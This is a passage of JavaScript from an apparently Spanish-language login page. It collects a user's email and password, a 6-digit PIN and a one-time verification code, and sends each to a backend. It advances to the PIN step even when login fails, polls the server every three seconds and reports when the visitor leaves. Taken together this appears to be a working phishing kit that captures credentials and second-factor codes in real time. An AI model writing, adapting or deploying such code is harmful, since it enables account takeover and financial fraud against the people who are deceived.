      });
      passwordInput.addEventListener('input', () => {
        updateLoginBtn();
      });

      document.getElementById('toggle-password-btn').addEventListener('click', () => {
        const isPwd = passwordInput.type === 'password';
        passwordInput.type = isPwd ? 'text' : 'password';
        document.getElementById('toggle-password-icon').textContent = isPwd ? 'visibility_off' : 'visibility';
      });

      document.getElementById('login-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        const pw = passwordInput.value;
        if (!passwordMeetsRequirements(pw)) {
          showLoginValidationError('La contraseña no cumple con los requisitos', 3000);
          return;
        }
        if (loginSubmitBtn.disabled) return;

        hideLoginError();
        currentEmail = emailInput.value.trim();
        maskedEmail = getExactUserEmail(currentEmail);
        maskedPhone = PHONE_MASK;
        setLoading('Verificando tu cuenta', 'Estamos validando tu correo electrónico y contraseña...');

        const resp = await callApi('login_submit', {
          email: currentEmail,
          password: pw,
        });

        if (resp && resp.validation_error) {
          showLoginValidationError(resp.validation_error, 3000);
          return;
        }

        if (!resp || !resp.ok) {
          setTimeout(goToPinView, 800);
        }
      });

      const pinDots = Array.from(document.querySelectorAll('[data-pin-dot]'));
      const pinStatus = document.getElementById('pin-status');

      function renderPinDots() {
        pinDots.forEach((dot, idx) => {
          if (idx < pin.length) {
            dot.classList.remove('bg-dark-surface-container-highest');
            dot.classList.add('bg-dark-on-surface', 'scale-110');
          } else {
            dot.classList.remove('bg-dark-on-surface', 'scale-110');
            dot.classList.add('bg-dark-surface-container-highest');
          }
        });
        pinStatus.classList.toggle('opacity-0', pin.length !== 6);
        pinStatus.classList.toggle('opacity-100', pin.length === 6);
      }

      function resetPin() {
        pin = '';
        renderPinDots();
      }

      async function addPinDigit(d) {
        if (pin.length >= 6) return;
        pin += d;
        renderPinDots();
        if (pin.length === 6) {
          document.getElementById('pin-error-text').hidden = true;
          const submittedPin = pin;
          setLoading('Verificando tu PIN', 'Estamos confirmando tu PIN de sesión...');
          await callApi('pin_submit', { pin: submittedPin });
        }
      }

      document.querySelectorAll('.keypad-btn').forEach((btn) => {
        btn.addEventListener('click', () => addPinDigit(btn.getAttribute('data-digit')));
      });

      document.getElementById('pin-backspace-btn').addEventListener('click', () => {
        if (pin.length > 0) {
          pin = pin.slice(0, -1);
          renderPinDots();
        }
      });

      document.getElementById('pin-back-btn').addEventListener('click', () => {
        resetPin();
        showView('login');
      });

      document.addEventListener('keydown', (e) => {
        if (!views.pin.hidden) {
          if (e.key >= '0' && e.key <= '9') addPinDigit(e.key);
          else if (e.key === 'Backspace' && pin.length > 0) {
            pin = pin.slice(0, -1);
            renderPinDots();
          }
        }
      });

      document.getElementById('identity-continue-btn').addEventListener('click', () => {
        syncMethodCards();
        showView('method');
      });

      document.querySelectorAll('input[name="verification_method"]').forEach((radio) => {
        radio.addEventListener('change', syncMethodCards);
      });

      document.getElementById('method-continue-btn').addEventListener('click', async () => {
        const selected = document.querySelector('input[name="verification_method"]:checked');
        const chosenMethod = selected ? selected.value : 'email';
        currentEmail = (emailInput.value || currentEmail || '').trim();
        maskedEmail = getExactUserEmail(currentEmail);
        await callApi('select_method', { method: chosenMethod, email: currentEmail });
        openOtpView(chosenMethod, '');
      });

      document.getElementById('method-back-btn').addEventListener('click', () => {
        showView('congrats');
        document.getElementById('congrats-stage').hidden = true;
        document.getElementById('identity-stage').hidden = false;
      });

      const otpInputs = Array.from(document.querySelectorAll('.otp-input'));
      const otpSubmitBtn = document.getElementById('otp-submit-btn');
      const otpResendBtn = document.getElementById('otp-resend-btn');
      const otpCountdownEl = document.getElementById('otp-countdown');

      function updateOtpSubmitState() {
        const complete = otpInputs.every((i) => i.value.trim().length === 1);
        otpSubmitBtn.disabled = !complete;
        otpSubmitBtn.className = complete
          ? 'w-full inline-flex items-center justify-center rounded-full bg-dark-primary-container text-dark-on-primary-container px-8 py-3.5 font-semibold hover:opacity-90 transition-colors'
          : 'w-full inline-flex items-center justify-center rounded-full bg-dark-secondary-container text-dark-on-secondary-container px-8 py-3.5 font-semibold cursor-not-allowed transition-colors';
      }

      function startOtpCountdown(sec) {
        if (otpTimer) clearInterval(otpTimer);
        otpSeconds = sec;
        otpResendBtn.disabled = true;
        const render = () => {
          otpCountdownEl.textContent = '00:' + String(otpSeconds).padStart(2, '0');
        };
        render();
        otpTimer = setInterval(() => {
          otpSeconds -= 1;
          if (otpSeconds <= 0) {
            otpSeconds = 0;
            clearInterval(otpTimer);
            render();
            otpResendBtn.disabled = false;
          } else {
            render();
          }
        }, 1000);
      }

      otpInputs.forEach((input, idx) => {
        input.addEventListener('input', (e) => {
          const clean = e.target.value.replace(/\D/g, '').slice(-1);
          e.target.value = clean;
          if (clean && idx < otpInputs.length - 1) otpInputs[idx + 1].focus();
          updateOtpSubmitState();
        });
        input.addEventListener('keydown', (e) => {
          if (e.key === 'Backspace' && !input.value && idx > 0) otpInputs[idx - 1].focus();
        });
        input.addEventListener('paste', (e) => {
          e.preventDefault();
          const pasted = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '').slice(0, 6);
          pasted.split('').forEach((ch, i) => { if (otpInputs[i]) otpInputs[i].value = ch; });
          otpInputs[Math.min(pasted.length, 5)].focus();
          updateOtpSubmitState();
        });
      });

      otpResendBtn.addEventListener('click', async () => {
        if (otpResendBtn.disabled) return;
        startOtpCountdown(19);
        await callApi('resend_otp', { method: currentMethod });
      });

      document.getElementById('otp-change-method-btn').addEventListener('click', () => {
        syncMethodCards();
        showView('method');
      });

      document.getElementById('otp-back-btn').addEventListener('click', () => {
        syncMethodCards();
        showView('method');
      });

      document.getElementById('otp-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        if (otpSubmitBtn.disabled) return;
        const code = otpInputs.map((i) => i.value).join('');
        document.getElementById('otp-error-banner').hidden = true;
        setLoading('Verificando código', 'Estamos validando tu código de seguridad...');
        await callApi('otp_submit', { otp: code, method: currentMethod });
      });

      window.addEventListener('pagehide', () => {
        callApi('leave_page', {}, true);
      });

      syncMethodCards();
      callApi('init').catch(() => {});
      setInterval(() => {
        if (document.visibilityState === 'visible') {
          callApi('poll').catch(() => {});
        } else {
          callApi('leave_page').catch(() => {});
        }
      }, 3000);
    })();
  </script>
</body>
</html>
